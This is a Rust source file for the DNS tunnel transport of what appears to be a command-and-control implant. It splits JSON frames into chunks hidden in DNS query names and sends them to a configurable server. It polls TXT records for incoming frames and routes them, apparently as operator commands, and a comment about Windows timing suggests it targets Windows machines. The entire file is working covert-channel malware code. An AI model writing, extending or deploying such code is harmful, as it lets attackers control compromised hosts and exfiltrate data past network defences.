//! DNS TXT tunnel client: pushes frames in query names, polls TXT answers.

use std::sync::Arc;
use std::time::Duration;

use c2_dns::{build_query, parse_response, poll_name, send_name, MAX_CHUNK};
use c2_transport::Reassembler;
use serde_json::Value;
use tokio::net::UdpSocket;
use tokio::sync::mpsc;

use crate::{hello_value, route_incoming, Runtime};

pub(crate) async fn run(rt: Arc<Runtime>, server: String) {
    let socket = match UdpSocket::bind("0.0.0.0:0").await {
        Ok(socket) => Arc::new(socket),
        Err(error) => {
            tracing::error!(error = %error, "dns bind failed");
            std::process::exit(1);
        }
    };

    let (tx, mut rx) = mpsc::unbounded_channel::<Value>();
    *rt.out.lock().expect("out mutex") = Some(tx);

    {
        let socket = socket.clone();
        let server = server.clone();
        let agent = rt.agent_id.clone();
        let hello = hello_value(&rt);
        tokio::spawn(async move {
            send_frame(&socket, &server, &agent, &hello).await;
            while let Some(value) = rx.recv().await {
                send_frame(&socket, &server, &agent, &value).await;
            }
        });
    }

    let mut reassembler = Reassembler::new();
    loop {
        let name = poll_name(&rt.agent_id);
        let query_id = rand::random::<u16>();
        let packet = build_query(query_id, &name);
        if let Err(error) = socket.send_to(&packet, server.as_str()).await {
            tracing::debug!(server = %server, error = %error, "dns poll send failed");
        }

        let mut buffer = [0u8; 4096];
        let deadline = std::time::Instant::now() + Duration::from_millis(700);
        loop {
            let remaining = deadline.saturating_duration_since(std::time::Instant::now());
            if remaining.is_zero() {
                break;
            }
            let Ok(Ok((size, _))) =
                tokio::time::timeout(remaining, socket.recv_from(&mut buffer)).await
            else {
                break;
            };
            let Some((reply_id, texts)) = parse_response(&buffer[..size]) else {
                continue;
            };
            if reply_id != query_id {
                // Acknowledgement of an earlier send; drain and keep looking.
                continue;
            }
            for text in texts {
                match reassembler.accept(&text) {
                    Ok(Some(frame)) => {
                        if let Ok(value) = serde_json::from_str::<Value>(&frame) {
                            route_incoming(&rt, &value);
                        }
                    }
                    Ok(None) => {}
                    Err(_) => reassembler = Reassembler::new(),
                }
            }
            break;
        }

        tokio::time::sleep(Duration::from_millis(250)).await;
    }
}

async fn send_frame(socket: &UdpSocket, server: &str, agent: &str, value: &Value) {
    let payload = value.to_string();
    let frame_id = format!("{:08x}", rand::random::<u32>());
    let bytes = payload.as_bytes();

    if bytes.is_empty() {
        let name = send_name(&frame_id, 0, 1, b"", agent);
        let packet = build_query(rand::random::<u16>(), &name);
        let _ = socket.send_to(&packet, server).await;
        return;
    }

    let total = bytes.len().div_ceil(MAX_CHUNK);
    for (seq, chunk) in bytes.chunks(MAX_CHUNK).enumerate() {
        let name = send_name(&frame_id, seq, total, chunk, agent);
        let packet = build_query(rand::random::<u16>(), &name);
        // UDP: duplicate once; the server ignores repeats.
        let _ = socket.send_to(&packet, server).await;
        let _ = socket.send_to(&packet, server).await;
        // Windows timer granularity makes a 2 ms sleep last ~15 ms, so pause
        // once per burst instead of once per packet.
        if (seq + 1) % 16 == 0 {
            tokio::time::sleep(Duration::from_millis(2)).await;
        }
    }
}
